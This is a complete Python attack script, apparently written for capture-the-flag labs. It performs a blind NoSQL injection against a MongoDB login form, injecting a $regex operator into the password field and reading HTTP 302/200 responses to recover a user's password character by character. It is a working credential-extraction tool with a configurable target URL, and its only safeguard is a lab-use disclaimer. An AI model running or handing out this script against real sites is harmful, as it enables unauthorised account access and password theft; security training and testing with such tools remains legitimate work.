#!/usr/bin/env python3
"""
NoSQL blind-injection password enumerator (MongoDB $regex operator).

Infers a password one character at a time from the HTTP response:
  302 (redirect to dashboard) = regex matched   -> character correct
  200 (stays on login page)   = regex no match   -> wrong character

For authorised lab use only (TryHackMe / HTB / your own targets).

Fixes the classic infinite-loop bug: the original used a trailing `.*`
in the regex, so `^<prefix>.*` matched everything and every digit
returned 302 -> the while-loop never terminated. Here there is no `.*`,
and an end-anchor test `^<password>$` detects completion.
"""

import string
import requests

# --- config ---------------------------------------------------------------
URL     = "http://TARGET-IP/login.php"      # <-- set target
USER    = "john"
CHARS   = string.digits                     # john's pw was numeric; use
                                            # string.ascii_lowercase + string.digits + string.punctuation for unknown
MAX_LEN = 32                                # safety cap so it can never run forever
# --------------------------------------------------------------------------


def matches(regex: str) -> bool:
    """True if USER's password matches `regex` (302 == match)."""
    payload = {
        "user": USER,
        "pass[$regex]": regex,
        "remember": "on",
    }
    r = requests.post(URL, data=payload, allow_redirects=False)
    return r.status_code == 302


def enumerate_password() -> str:
    password = ""
    for _ in range(MAX_LEN):
        # termination: does the exact current string already match? then we're done
        if password and matches(f"^{password}$"):
            break

        found = False
        for c in CHARS:
            # no trailing .*  -> matches the NEXT char specifically, not "anything after"
            if matches(f"^{password}{c}"):
                password += c
                print(f"[+] {password}")
                found = True
                break

        if not found:            # no char extended it -> end of password
            break
    return password


if __name__ == "__main__":
    pw = enumerate_password()
    print(f"\n[*] Full password: {pw}")
